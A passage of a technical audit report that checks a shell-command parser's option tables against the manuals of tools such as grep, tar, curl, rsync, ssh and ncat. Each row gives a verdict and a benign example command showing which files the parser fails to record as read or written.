| P-jq | shellparse.py:702 | jq: no pattern options (-f handled at line 1955) | [src: JQ-MAN] at 1956 | jq.1.prebuilt | "This changes the filter argument to be interpreted as a filename" | SUPPORTED | |
| P-yq | shellparse.py:702 | yq -f --from-file supply the expression | none cited | mikefarah root.go; kislyuk README | root.go: `"front-matter", "f"`; `"from-file", ""` "Load expression from specified file." | CONTRADICTED | `--from-file` right (mikefarah). `-f` is --front-matter in mikefarah yq. `yq -f extract '.a' doc.md` -> reader: reads `.a`, `doc.md`. |
| P-perl | shellparse.py:703 | perl -e -E supply the program | none cited (PERLRUN at 579) | perlrun.pod | "B<-e> I<commandline> may be used to enter one line of program." | SUPPORTED | |
| P-aliases | shellparse.py:704-706 | egrep fgrep zgrep gsed gawk mawk gojq copy the base | none cited | as A-rows | as A-rows | PARTLY | Same gaps as A-gawk / A-mawk. |
| R-grep | shellparse.py:708 | grep -f --file --exclude-from read a file | none cited | man7 grep.1 | "--exclude-from=FILE Skip files whose base name matches any of the file-name globs read from FILE" | SUPPORTED | |
| R-rg | shellparse.py:708 | rg -f --file --ignore-file read a file | none cited | ripgrep defs.rs | --ignore-file "PATH"; -f "PATTERNFILE" | SUPPORTED | Missing (current master): `--in`, `--in0` "Read paths to search from the given text file." |
| R-sed | shellparse.py:709 | sed -f --file read a file | none cited | GNU sed manual; macOS man sed | macOS "-f command_file Append the editing commands found in the file" | SUPPORTED | |
| R-awk | shellparse.py:709 | awk -f --file read a file | none cited | POSIX awk; gawk "Options" | gawk "-i source-file ... Read an awk source library from source-file." | PARTLY | Missing gawk -E/--exec, -i/--include; mawk -W exec. |
| R-jq | shellparse.py:709-710 | jq --slurpfile --rawfile read a file | none cited | jq.1.prebuilt | "This option reads all the JSON texts in the named file" | SUPPORTED | |
| R-tar | shellparse.py:712 | tar -T -X --exclude-from read a file | none cited | tar.texi | "--files-from=file", "-T", "--exclude-from=file", "-X" | PARTLY | Missing `--files-from` (the long name of -T), and `-g` / `--listed-incremental` (snapshot read). `tar -x -f a.tar --files-from list.txt` -> `list.txt` not drawn. |
| R-missing | shellparse.py:708-715 | (absent) read-file options of programs in this list | none | ack POD; ag.1.md; diffutils.texi; coreutils.texi; fd.1; file.1; tree.1; mikefarah root.go | ack "--files-from=FILE The list of files to be searched is specified in FILE"; ag "-p --path-to-ignore STRING"; diff "-X file"; du "-X file"; sort "--random-source=file", "--files0-from=file"; fd "--ignore-file path"; file "-f namefile", "-m magicfiles"; tree "--gitfile[=]file"; yq "--from-file", "--split-exp-file" | CONTRADICTED | Files these options name are read but nothing draws them. Examples: `diff -r -X ex.txt d1 d2` -> `ex.txt` not drawn; `du -X ex.txt src` -> not drawn; `file -f names.txt` -> nothing; `fd --ignore-file ign.txt foo src` -> `ign.txt` not drawn; `yq --from-file q.yq doc.yml` -> reads `doc.yml` only. |
| W-sort | shellparse.py:719 | sort -o --output write a file | none cited | coreutils.texi "sort invocation" | "-o output-file / --output=output-file" | SUPPORTED | |
| W-iconv | shellparse.py:719 | iconv -o --output write a file | none cited | man7 iconv.1 | "-o outputfile Use outputfile for output." | SUPPORTED | glibc iconv; POSIX and macOS iconv have no -o. |
| W-tree | shellparse.py:719 | tree -o writes a file | none cited | tree.1 | "-o filename Send output to filename." | SUPPORTED | |
| W-sdiff | shellparse.py:720 | sdiff -o --output write a file | [src: GNU-SDIFF] | diffutils.texi "sdiff Options" | "Put merged output into file." | SUPPORTED | |
| W-missing | shellparse.py:716-725 | (absent) write-file options of programs in this list | none | macOS man base64; macOS man install; tar.texi; mikefarah root.go | base64 "[-o output_file]"; install "[-M metalog]"; tar "--index-file=file Send verbose output to file"; yq "-s, --split-exp ... print each result (or doc) into a file" | CONTRADICTED | Not drawn as writes: `base64 -i in.bin -o out.txt` (macOS) -> `out.txt` drawn as a READ; tar `--index-file=log.txt`, `-g snap.db` (snapshot written); install -M (macOS); yq -s. |

#### Part 3. `_split_args` (shellparse.py:818-865)

Pages: posix-xbd-chap12.html (12.1 Utility Argument Syntax, 12.2 Utility Syntax Guidelines), glibc-argument-syntax.html.

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| S1 | shellparse.py:839-842 | `--opt=value` is one option with its value, for any long option | [src: GLIBC-ARGUMENT-SYNTAX] | glibc Argument Syntax | "To specify an argument for a long option, write --name=value." | SUPPORTED | |
| S1b | shellparse.py:839-861 | long options are matched only by their full name | none cited | glibc Argument Syntax | "Users can abbreviate the option names as long as the abbreviations are unique." | CONTRADICTED | Abbreviations are not read. `sort --out out.txt in.txt` -> reader: reads `out.txt` and `in.txt`, no write (GNU sort writes `out.txt`). |
| S1c | shellparse.py:851-854 (vo) | a long option in VALUE_OPTS takes the next word | none cited at this line | tar.texi "Long Options"; glibc Argument Syntax | tar: "It can be separated from the option name either by an equal sign, or by any amount of white space" | SUPPORTED | glibc's page itself shows only `--name=value`; the separate-word form is stated by tar.texi (and is what getopt_long does for required arguments; the getopt_long page was not opened). |
| S2 | shellparse.py:855-860 | `-Xvalue`: a short value option with its value in the same word | [src: POSIX-XBD-12] | XBD 12.1 item 2; glibc | "a conforming implementation shall also permit ... the option and option-argument in the same argument string"; glibc "-o foo and -ofoo are equivalent" | SUPPORTED | Wrong for programs whose options are single-dash words (xxd `-len`, `-seek`; find `-name` is safe only because find's handler reads `args` itself). See N-xxd. |
| S3 | shellparse.py:861-866 | bundled flags whose LAST letter takes a value: the next word is that value | [src: POSIX-XBD-12] [src: GLIBC-ARGUMENT-SYNTAX] | XBD 12.2 Guideline 5 | "One or more options without option-arguments, followed by at most one option that takes an option-argument, should be accepted when grouped" | SUPPORTED | `grep -rA 3 foo src` and `tar -xzf a.tar` read right. |
| S3b | shellparse.py:861-867 | bundled flags where a MIDDLE letter takes a value: all letters become flags, rest of the word is dropped | none cited | XBD 12.1 item 2 + Guideline 5; glibc | glibc "An option and its argument may or may not appear as separate tokens" | PARTLY | getopt gives the rest of the word to the first letter that takes a value (`tar -xfv a.tar`: archive named `v`, member `a.tar`). The reader yields nothing for that command. Not a guideline-conforming form, so rare; the code just does not read it. |
| S4 | shellparse.py:833-838 | `--` ends the options; later words are operands; a `--` that is an option's value is consumed as the value | none cited at this line | XBD 12.2 Guideline 10; glibc | "The first -- argument that is not an option-argument should be accepted as a delimiter" | SUPPORTED | `grep -e -- notes.txt` -> reads `notes.txt` (pattern `--`): right. |
| S4b | shellparse.py:833 + is_pathish (line 109) | operands after `--` that begin with `-` | none cited | XBD 12.2 Guideline 10 | "Any following arguments should be treated as operands, even if they begin with the '-' character." | CONTRADICTED | `_split_args` keeps them as operands (right), but `is_pathish` then drops any word starting with `-`. `cp -- -x.txt out.txt` -> reader: writes `out.txt`, skipped not_pathish (the source `-x.txt` is not drawn as read). |
| S5 | shellparse.py:831-832 | an empty word is never a file and is dropped before anything else | none cited (comment: macOS `sed -i ''`) | gawk-invoking.html; macos-zgrep.man.txt | gawk: "It is possible to invoke awk with an empty program: awk '' datafile1 datafile2"; grep: "An empty expression matches every line." | CONTRADICTED | Dropping the word shifts the operands, so for pattern-first programs the first file becomes the pattern. `grep '' notes.txt` -> reader: nothing read; `awk '' data1.txt data2.txt` -> reads `data2.txt` only. The macOS `sed -i ''` case is better handled by a sed -i dialect entry (D-sed note). |
| S6 | shellparse.py:833 | a lone `-` is an operand | none cited | glibc | "A token consisting of a single hyphen character is interpreted as an ordinary non-option argument." | SUPPORTED | |
| S7 | shellparse.py:833-865 | options are still read after operands (`grep foo src -r`) | none cited | XBD 12.2 Guideline 9; glibc | POSIX "All options should precede operands"; glibc "normally make it appear as if all the option arguments were specified before all the non-option arguments" | PARTLY | Matches GNU getopt (permuting), not BSD/macOS getopt, which stops at the first operand. Effect is small: a later word starting with `-` is not drawn either way (`is_pathish`). |
| S8 | shellparse.py:847-850 | a two-value option consumes two words and keeps the second | none cited | jq.1.prebuilt | "--slurpfile variable-name filename" | SUPPORTED | |
| S9 | shellparse.py:845-846 | an edition-dependent option skips the next word and is reported as skipped | [src: GNU-STAT] [src: STAT-MACOS] (at 685) | as D-stat | as D-stat | SUPPORTED | The joined form (`stat -f%z f`) is not flagged as edition-dependent (falls to bundled flags); harmless. |
| S10 | (VALUE_OPTS design) | an option with an OPTIONAL value is left out, so the next word is not taken | [src: GNU-DIFF] [src: AG-MAN] [src: GNU-LS] | XBD 12.1 item 2 | "it shall not treat the next argument (if any) as the option-argument for that option" | SUPPORTED | |

##### Programs whose own syntax breaks the guidelines

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| N-find | shellparse.py:594, 2056-2081 | find's single-dash primaries (`-name x`) are walked by the find handler over `args`, not by `_split_args` | [src: GNU-FIND] at 2071 (only -delete) | man7 find.1; POSIX find | "find [-H] [-L] [-P] [-D debugopts] [-Olevel] [starting-point...] [expression]" | PARTLY | Handled: start points before the first `-`/`(`/`!`, -exec family, -fprint family. Not handled: `-D debugopts`, `-Olevel` (nothing searched), `-files0-from file` (not read), and `.` as a start point (dropped by `is_pathish`). `find -D tree src -name x` -> nothing searched. |
| N-dd | shellparse.py:1990-1997 | dd `if=` / `of=` operands read / write | [src: POSIX-DD] | POSIX dd OPERANDS | "if=file Specify the input pathname" ; "of=file Specify the output pathname" | SUPPORTED | `dd if=in.img of=out.img bs=1M` -> reads `in.img`, writes `out.img`. |
| N-tar-old | shellparse.py:2136-2160 | tar old style: first word without a dash is a clump of letters; arguments follow in order; only f, b, C consume one | [src: GNU-TAR] | tar.texi "Old Option Style" | "When options that need arguments are given together with the command, all the associated arguments follow, in the same order as the options." | PARTLY | Rule right, but only `f`, `b`, `C` are treated as taking an argument. Also T, X, g, F, K, L, N, V (and H, I) take one. `tar xfT a.tar list.txt` -> reads `a.tar` only (`list.txt` lost); `tar cfV a.tar MyLabel src` -> reads `MyLabel`. |
| N-head-tail | shellparse.py:105, 115, 855-866 | `head -5`, `tail -5f`: read as flags; `tail +5`: operand rejected by `_NUMERIC` | none cited | coreutils.texi head/tail invocation; POSIX head, tail | "tail also supports an obsolete usage tail -[num][bcl][f] [file]" | SUPPORTED | Right by effect: `tail +5 log.txt` -> reads `log.txt`; `tail -5f log.txt` -> reads `log.txt`; `head -5 notes.txt` -> reads `notes.txt`. Not handled on purpose; it just works. |
| N-sort-pos | shellparse.py:105, 115 | `sort +1 -2 data.txt`: `+1` rejected by `_NUMERIC`, `-2` read as a flag | none cited | coreutils.texi "sort invocation" | "sort supports a traditional origin-zero syntax +pos1 [-pos2] for specifying sort keys" | SUPPORTED | Right by effect: reads `data.txt`. A key like `+1b` would not match `_NUMERIC` and would be drawn as a read file (made-up case; not run). |
| N-xxd | shellparse.py:656, 855-860, 2165-2170 | xxd's single-dash long options | none cited | xxd.1 | "-l len \| -len len", "-c cols \| -cols cols" | CONTRADICTED | `-len` is split as `-l` + `en`, then the number becomes the first operand, so the real input file is read as the OUTPUT. `xxd -len 16 in.bin` -> writes `in.bin`. |
| N-ack-m | shellparse.py:572 | ack `-m=NUM` (an `=` after a short option) | [src: ACK-MAN] | ack POD | "B<-m=I<NUM>>, B<--max-count=I<NUM>>" | SUPPORTED | `-m=5` falls to bundled flags; nothing taken as a file. |

#### Count

Rows by verdict (Part 1: 44 rows; Part 2: 37 rows; Part 3: 21 rows; total 102):
- SUPPORTED: 54 (Part 1: 20, Part 2: 21, Part 3: 13)
- PARTLY: 30 (Part 1: 18, Part 2: 8, Part 3: 4)
- NOT IN MANUAL: 3 (Part 2: D-gsed, A-gsed, T-gojq)
- CONTRADICTED: 15 (Part 1: 6, Part 2: 5, Part 3: 4)
- Rows with no [src] cited: most rows (every VALUE_OPTS entry except ag, ack, jq, perl, diff, tar, sdiff, ls, fd,
  column, stat, mkdir; every PATTERN_OPTS, TWO_VALUE_OPTS and most FILE_READ/WRITE entries; the alias loop except
  the nc names). That is itself a finding.

##### CONTRADICTED rows (made-up example -> what the reader yields)

1. V-ack (line 572-573): `ack -t perl foo lib` -> searched `foo`, `lib`; `perl` taken as the pattern. ack writes `-t TYPE` with a separate word.
2. V-yq (line 578): `yq -f extract '.a' doc.md` -> reads `.a`, `doc.md`. In mikefarah yq `-f` is --front-matter.
3. V-cp (line 605), macOS: `cp -S a.txt b.txt` -> nothing. macOS `-S` is a flag.
4. V-install (line 607), macOS: `install -S a.txt /opt/b.txt` -> nothing. macOS `-S` is a flag.
5. V-ls (line 640-642), macOS: `ls -lT notes` -> nothing searched. macOS `-I`, `-T`, `-w` are flags.
6. V-base64 (line 650), macOS: `base64 -i in.bin -o out.txt` -> reads `in.bin`, `out.txt`; no write.
7. D-missing (line 688): the edition-dependent options above (and sed -i/-I) are not in DIALECT_OPTS. `sed -i .bak 's/a/b/' notes.txt` -> writes `notes.txt` and `s/a/b/`.
8. A-batcat (line 690): `batcat -l python notes` -> reads `notes`, `python`; `bat --pager less notes.md` -> reads `less`, `notes.md`.
9. P-yq (line 702): same as 2 (`-f` listed as a pattern option).
10. R-missing (lines 708-715): `diff -r -X ex.txt d1 d2` -> `ex.txt` not drawn; `file -f names.txt` -> nothing; `ack --files-from=list.txt foo` -> nothing; `yq --from-file q.yq doc.yml` -> reads `doc.yml` only.
11. W-missing (lines 716-725): `tar -c -f a.tar --index-file=log.txt src` -> `log.txt` not drawn as written; macOS base64 `-o` drawn as read.
12. S1b (lines 839-861): `sort --out out.txt in.txt` -> reads `out.txt`, `in.txt`; no write.
13. S4b (line 833 + is_pathish): `cp -- -x.txt out.txt` -> writes `out.txt`; `-x.txt` dropped.
14. S5 (lines 831-832): `grep '' notes.txt` -> nothing read; `awk '' data1.txt data2.txt` -> reads `data2.txt` only.
15. N-xxd (lines 656, 855-860): `xxd -len 16 in.bin` -> writes `in.bin`; `xxd -R always in.bin` -> reads `always`, writes `in.bin`.

V-yq and P-yq are the same fault counted in two tables.

##### Missing value options that make the reader draw a wrong file (PARTLY rows, worst first)

- xxd `-R when` (V-xxd): `xxd -R always in.bin` -> writes `in.bin`.
- sort `--compress-program PROG` (V-sort): `sort --compress-program gzip data.txt` -> reads `gzip`; the program is not drawn as run.
- rg `--pre COMMAND`, `--engine`, `--type-clear` (V-rg): `rg --pre ./conv.sh foo src` -> `./conv.sh` not drawn.
- tar `--files-from`, `-V`, `-g`, `-F`, `--to-command` (V-tar, N-tar-old): `tar -x -f a.tar --files-from list.txt` -> `list.txt` lost.
- gawk `-E`, `-i`; mawk `-W exec` (V-awk, A-gawk, A-mawk): `gawk -E prog.awk data.txt` -> `prog.awk` not drawn.
- ag `-p`, `--ignore-dir`, `--pager` (V-ag): `ag -p ign.txt foo src` -> searched `foo`, `src`.
- jq `--library-path` (V-jq): `jq --library-path lib '.a' data.json` -> reads `.a`.
- diff `-D` (V-diff): `diff -D DEBUG a.c b.c` -> reads `DEBUG`.
- grep `--binary-files`, `--directories`, `--devices` (V-grep).
- column `-n`, `-O` and long forms (V-column); tree `-T`, `-H` (V-tree); fd `--newer`/`--older` aliases (V-fd); strings `-T`, `-U`, `-s` (V-strings); file `-e`, `-P` (V-file); sdiff `-I` (V-sdiff).

##### Side finding (outside these tables)

- `is_pathish('.')` is false because `.` matches `_NUMERIC` (line 105). `find . -name x` draws nothing searched; the same applies to `..`. Worth its own check.

### rows-C-network

### Rows C: network and remote programs (shellparse.py, worktree `joined`)

Read-only audit against the tools' own manuals. Code: `kavach/lineage/shellparse.py` (line numbers from the
`joined` worktree on 2026-12-06). Manuals opened: saved copies in the mapper-rules-sources folder where they
exist (ssh.1, scp.1, sftp.1, rsync.1.md, openbsd-nc.1, nmap-ncat-man.html, socat-doc.html, httpie-http.1,
httpie-README.md, xh.1, git.adoc); otherwise fetched fresh on 2026-12-06 from the official page (curl.se
manpage for curl 8.24.0, GNU wget manual, mosh.1 from the mosh repo, docker/cli and docker/compose reference
pages, kubernetes website kubectl pages, aria2c.rst, smbclient.1.xml, RFC 9110, RFC 5789, npm-config.md,
git-remote.adoc, urls.adoc, FreeRDP cmdline.h). Reader outputs below come from running `parse_shell(cmd,'/w')`.

Verdict words: SUPPORTED, PARTLY, NOT IN MANUAL, CONTRADICTED.

#### Part 1. Option tables

##### 1a. curl and wget (no [src] id exists for curl or wget in reading_sources.json)

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| T-curl-V | shellparse.py:589-597 | curl options that take the next word (56 names) | none cited | curl.se man page (curl 8.24.0), each option heading | "-o, --output <file>"; "--expand-url" shown under Variables | PARTLY | Every listed name is shown with a value in the manual (`--expand-url` is the `--expand-` prefix form of `--url`, Variables section). Missing names that take a value and matter: `--expand-data` / `--expand-json` / any `--expand-*` (send data, see C-curl-send), `--etag-save`, `--etag-compare`, `--libcurl`, `--hsts`, `--alt-svc`, `--netrc-file`, `--ssl-sessions`, `--url-query`, `--proxy-header`, `--preproxy`, `--socks4/4a/5/5-hostname`, `--doh-url`, `--connect-to`, `-P/--ftp-port`, `--mail-rcpt`, `--mail-from`, `-t`. Their value is taken as an operand; because only URL-shaped operands are read, the effect is small, except `--doh-url https://dns.example/q` whose host is then drawn as a fetch target (the DoH server is contacted, so this is not wrong in kind). No `--etag-save` etc. write is drawn (see T-curl-W). |
| T-curl-R | shellparse.py:708 | curl options whose value is a file curl READS: `-T --upload-file -K --config` | none cited | curl man page: -T, -K, -b, -H, --etag-compare, --netrc-file, --hsts, --variable, --url-query | -T: "Upload the specified local file to the remote URL." -b: "If no "=" symbol is used ... treated as a filename" | PARTLY | The four listed are right (`-T -` and `-T .` are standard input: reader gives `not_pathish` skip, fine). Missing reads: `-b FILE` (no `=`), `-H @file`, `--etag-compare`, `--netrc-file`, `--hsts`, `--alt-svc`, `--variable name@file`, `--url-query name@file`, `--data-urlencode name@file` (C-curl-dfile). Example: `curl -b cookies.txt https://a.example/x` gives no read. |
| T-curl-W | shellparse.py:716-717 | curl options whose value is a file curl WRITES: `-o --output -D --dump-header -c --cookie-jar --trace --trace-ascii --stderr` | none cited | curl man page: -o, -O, -J, --output-dir, --create-dirs, --etag-save, --libcurl, --hsts | -O: "Write output to a local file named like the remote file we get."; --etag-save: "Save an HTTP ETag to the specified file." | PARTLY | Listed ones agree with the manual (`-o -` is stdout: "single minus to force the output to stdout"... reader skips `-`). Missing: `-O/--remote-name` and `--remote-name-all` (a flag; writes a file named from the URL in the current directory), `-J` (server-chosen name), `--output-dir DIR` (prepended to `-o`/`-O` names: reader draws `-o f.txt` as `./f.txt`, not `out/f.txt`), `--create-dirs` (makes directories), `--etag-save`, `--libcurl`, `--hsts`, `--alt-svc`, `--ssl-sessions` (written back). Example: `curl --output-dir out -o f.txt https://a.example/x` yields writes `/w/f.txt` while curl writes `out/f.txt` (CONTRADICTED detail, listed in C list as C-curl-outdir). `curl -O https://a.example/x.tgz` yields no write. |
| T-wget-V | shellparse.py:598-601 | wget options that take the next word | none cited | GNU wget manual 2.2 Option Syntax and each option | "The space between the option accepting an argument and the argument may be omitted." | PARTLY | All listed names take a value. Missing ones that take a value: `--execute` (long form of `-e`, which is listed), `--config`, `--certificate`, `--private-key`, `--ca-certificate`, `--hsts-file`, `--warc-file`, `-l/--level`, `-Q`, `-D/--domains`, `-A`, `-R`, `-X`, `-I`, `--http-user`, `--proxy-user`, `--default-page`, `--bind-address`. Only `--execute "http_proxy=http://proxy.example:3128"` would put a URL into the operands (proxy host then drawn as a fetch target); the rest only hide a file name. |
| T-wget-R | shellparse.py:709 | wget reads: `-i --input-file --post-file --body-file` | none cited | wget manual: -i, --post-file, --body-file, --load-cookies, --config | -i: "Read URLs from a local or external file." --load-cookies: "Load cookies from file before the first HTTP retrieval." | PARTLY | Listed ones are right (`-i -` is standard input). Missing: `--load-cookies FILE`, `--config=FILE`, `--certificate`, `--private-key`, `--ca-certificate`, `--hsts-file`. Also: the URLs inside an `-i` file are not drawn (cannot be, file content). |
| T-wget-W | shellparse.py:718 | wget writes: `-O --output-document -o --output-file -a` | none cited | wget manual: -O, -o, -a, -P, --save-cookies | -O: "If '-' is used as file, documents will be printed to standard output" | PARTLY | Listed ones right; `-O -` / `-qO-` give no write (reader skips `-`), matching the manual. `-a` is listed but its long form `--append-output` is missing. Missing writes: `-P/--directory-prefix` (the directory "where all other files ... will be saved"), `--save-cookies`, `--warc-file`, `--rejected-log`, and the default download (wget with no `-O` writes a file named from the URL: not drawn). |

##### 1b. OpenSSH (ssh, scp, sftp), mosh, rsync

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| T-scp-V | shellparse.py:616-617 | scp options with a value: `-c -D -F -i -J -l -o -P -S -X` | OPENSSH-SCP | scp.1 (saved), SYNOPSIS | `.Op Fl c Ar cipher` ... `.Op Fl X Ar sftp_option` | SUPPORTED | Exactly the options the synopsis shows with an argument. Not drawn (no FILE_READ/WRITE row): `-F ssh_config`, `-i identity_file` (read), `-S program` (run: "Name of program to use for the encrypted connection"), `-J destination` (a jump host contacted). |
| T-rsync-V | shellparse.py:618-619 | rsync options with a value (15 names) | none cited | rsync.1.md (saved), OPTIONS intro and each entry | "you can either use the form `--option=param`, `--option param`" | PARTLY | All 15 take a value. Missing value options matter here, because a missed value becomes a SRC or DEST operand and is drawn as a local read or write: `--backup-dir`, `--compare-dest`, `--copy-dest`, `--link-dest`, `--partial-dir`, `--password-file`, `--write-batch`, `--only-write-batch`, `--read-batch`, `--early-input`, `--timeout`, `--bwlimit`, `--suffix`, `--max-size`, `--min-size`, `--out-format`, `--address`, `--chown`, `--usermap`, `--iconv`, `--info`, `--debug`, `-B/--block-size`, `-M/--remote-option`, `-@/--modify-window`. Example: `rsync -av --backup-dir old src/ box.example:/d` yields reads `old` and `src/` (old is a directory on the receiver, not a source). See C-rsync-backupdir. |
| T-rsync-R | shellparse.py:711 | rsync reads `--exclude-from --include-from --files-from` | none cited | rsync.1.md: `--exclude-from=FILE`, `--include-from=FILE`, `--files-from=FILE`, `--password-file=FILE` | --password-file: "provide a password for accessing an rsync daemon via a file" | PARTLY | Listed three agree. Missing reads: `--password-file`, `--read-batch`, `--early-input`. Missing writes (no rsync FILE_WRITE row at all): `--log-file` (in VALUE_OPTS only), `--write-batch`, `--only-write-batch`. Example: `rsync --log-file sync.log a.txt b.txt` draws no write of `sync.log`. `-e COMMAND` (a program run) is not drawn. |
| T-ssh-V | shellparse.py:620-622 | ssh options with a value (22 letters) | none cited (comment "ssh(1) / sftp(1), OpenSSH") | ssh.1 (saved), SYNOPSIS | `.Op Fl B Ar bind_interface` ... `.Op Fl w Ar local_tun` | SUPPORTED | The 22 letters are exactly the synopsis options with an argument, including `-Q query_option`. Not drawn: `-F configfile`, `-i identity_file` (reads), `-E log_file` ("Append debug logs to log_file": a write), `-J destination` (jump host contacted), `-W host:port`, `-L/-R` forward targets, `-o ProxyCommand=...` (a command run). |
| T-sftp-V | shellparse.py:623 | sftp options with a value (14 letters) | none cited | sftp.1 (saved), SYNOPSIS | `.Op Fl b Ar batchfile` ... `.Op Fl X Ar sftp_option` | SUPPORTED | Exactly the synopsis list. |
| T-sftp-R | shellparse.py:712-713 | sftp `-b` is a file read | OPENSSH-SFTP | sftp.1, `-b batchfile` | "Batch mode reads a series of commands from an input batchfile" | SUPPORTED | Missing: `-F`, `-i` reads; `-D`/`-S` programs run. |
| T-mosh-V | shellparse.py:624 | mosh options with a value: `-p --port --ssh --predict --family --server --client` | none cited | mosh.1 (fetched from the mosh repo), OPTIONS | ".B \-\-ssh=\fICOMMAND\fP"; "\-p PORT[:PORT2], \-\-port=PORT[:PORT2]" | PARTLY | `-p PORT` is shown with a separate value. The long ones are shown only joined with `=` (`--ssh=COMMAND`, `--predict=WHEN`, `--family=inet`, `--server=COMMAND`, `--client=PATH`, `--port=PORT`): the separate-word form is NOT IN MANUAL (reader takes the next word, which is a guess). Missing (also `=` only): `--bind-server=`, `--experimental-remote-ip=`. `--ssh=COMMAND` and `--client=PATH` name programs run locally: not drawn. |

##### 1c. netcat family, socat, smbclient

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| T-nc-V | shellparse.py:625-627 | OpenBSD nc options with a value (21 letters); aliases netcat, nc.openbsd, netcat.openbsd (lines 682-683) | OPENBSD-NC | openbsd-nc.1 (saved), SYNOPSIS | `.Op Fl C Ar certfile` ... `.Op Fl Z Ar peercertfile` | SUPPORTED | Exactly the synopsis options with an argument. Alias note: the page is OpenBSD's; whether the command named `nc` or `netcat` on a given machine is the OpenBSD build is not in the command (on some systems `nc` is the traditional build, where `-e` runs a program). The reader assumes OpenBSD for `nc` and `netcat`; only the names `nc.traditional` / `netcat.traditional` are left unread. |
| T-ncat-V | shellparse.py:628-633 | ncat options with a value (39 names) | NMAP-NCAT | nmap-ncat-man.html (saved), Options Summary and option sections | "-c, --sh-exec <command>    Executes the given command via /bin/sh" | SUPPORTED | Every name is shown with a value (`--allow <host>`, `--ssl-cert <certfile.pem>` etc. in the option sections). Not drawn: `-o/--output`, `-x/--hex-dump` (write a file), `--lua-exec` (script run), `-e/-c` (program run), `--allowfile/--denyfile/--ssl-*` (files read). |
| T-socat-V | shellparse.py:634-635 | socat options whose value is a separate word: `-lf -r -R` | SOCAT-DOC | socat-doc.html (saved), OPTIONS | "-lf <logfile>"; "-r <file>"; "-b<size>" | SUPPORTED | Others are written joined (`-b<size>`, `-t<timeout>`, `-lp<progname>`, `-L<lockfile>`). Not drawn: `-lf`, `-r`, `-R` files are writes ("Dumps the raw (binary) data ... to the given file"); socat has no FILE_WRITE row. |
| T-smb-V | shellparse.py:636-640 | smbclient short options with a value (19) and long forms shown with a separate value (10) | SMBCLIENT-MAN | smbclient.1.xml (fetched), SYNOPSIS and OPTIONS terms | "-M\|--message NetBIOS name"; "-L\|--list" | PARTLY | Short list matches the synopsis exactly. Long list: 9 of 10 OPTIONS terms show a separate value; `--list` does not (term is "-L\|--list"; synopsis "-L\|--list=HOST"), so `--list host` as two words is NOT IN MANUAL. Not drawn: `-A authentication-file`, `-s configfile` (reads), `-T` tar file (`-Tc backup.tar` writes the next operand), `-c` command string (`put`/`get` files). |

##### 1d. aria2c, kubectl, HTTPie, xh

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
| T-aria-V | shellparse.py:667-669 | aria2c short options with a value: `-d -i -l -j -x -m -k -o -s -t -u -U -T -S -O -M -C -b -w -R` | ARIA2C-MAN | aria2c.rst (fetched), OPTIONS and "Optional arguments" | "If any spaces are inserted between the option name and the argument, the argument will be treated as URI" | CONTRADICTED | `-R` is `--remote-time [true\|false]` and `-S` is `--show-files [true\|false]`: optional arguments that must be joined, so the next word is a URI or file, not their value. `-C`, `-b`, `-w`: no such short option on the page (197 `option::` entries checked): NOT IN MANUAL. The other 16 are right. Example: `aria2c -R https://a.example/f.iso` yields no host (aria2c downloads from a.example). |
| T-aria-R | shellparse.py:715 | aria2c reads `-i --input-file` | ARIA2C-MAN | aria2c.rst `-i, --input-file=<FILE>` | "Downloads the URIs listed in FILE." | PARTLY | Right for `-i`. Missing: `-T/--torrent-file`, `-M/--metalink-file` (read; `-M -` is stdin). `--input-file` long form works only joined (`=`) since it is not in VALUE_OPTS: consistent with the page, which writes it with `=`. |
| T-aria-W | shellparse.py:721 | aria2c writes `-o --out -d --dir -l --log` | ARIA2C-MAN | aria2c.rst `-o`, `-d`, `-l` | -o: "It is always relative to the directory given in --dir"; -l: "If - is specified, log is written to stdout" | PARTLY | `-d DIR` is drawn as a write of the directory (fine). `-o FILE` is drawn relative to the working directory, but the page says it is relative to `-d`: `aria2c -d dl -o f.iso https://a.example/f.iso` yields writes `dl` and `f.iso` where aria2c writes `dl/f.iso` (C-aria-out). `-l -` is stdout (reader skips `-`). |
| T-kube-V | shellparse.py:670-671 | kubectl options with a value: `-f --filename -k --kustomize -n --namespace -c --container` | KUBECTL-APPLY | kubectl_apply, kubectl_cp, kubectl_options pages (fetched) | "-f, --filename strings"; "--context string"; "-s, --server string" | PARTLY | The 8 listed take a value. Missing global options with a value: `--context`, `--kubeconfig`, `-s/--server`, `--cluster`, `--user`, `--token`, `--as`, `-l/--selector`, `-o/--output`. Because the sub-command is taken as the first operand, a missed value becomes the sub-command: `kubectl --context prod apply -f app.yaml` yields nothing (the read of `app.yaml` is lost; C-kube-context). |
| T-http-V | shellparse.py:673-676 | HTTPie options with a value (29 names); alias `https` | HTTPIE-MAN | httpie-http.1 (saved) option entries | ".IP \"--output, -o FILE\""; "--verify ... Set to \"no\" ... or ... path to a CA_BUNDLE file" | SUPPORTED | Every listed name takes a value by its entry text (some entries print no placeholder but describe one, e.g. `--pretty`, `--verify`, `--ssl`). |
| T-http-W | shellparse.py:723-724 | HTTPie writes `-o --output` (http, https) | HTTPIE-MAN | httpie-http.1 `--output, -o FILE`, `--download, -d` | -d: "download it and store it in a file. The filename is guessed unless specified" | PARTLY | `-o` right. `-d` without `-o` writes a file whose name is guessed: not drawn. `--session PATH` (a session file read and updated) not drawn. |
| T-xh-V | shellparse.py:678-681 | xh options with a value (30 names); alias `xhs` | XH-MAN | xh.1 (saved) OPTIONS | "--raw=RAW"; "--generate=KIND" | SUPPORTED | All 30 are shown with a value. |
| T-xh-W | shellparse.py:725 | xh writes `-o --output` | XH-MAN | xh.1 `-o, --output=FILE` | "-o, --output=FILE" | SUPPORTED | Same `-d` and `--session=FILE` gaps as HTTPie. |

##### 1e. docker / podman and git option tables

| row id | code (file:line) | what the row says | source cited | manual + section opened | manual sentence (short quote) | verdict | note |
|---|---|---|---|---|---|---|---|
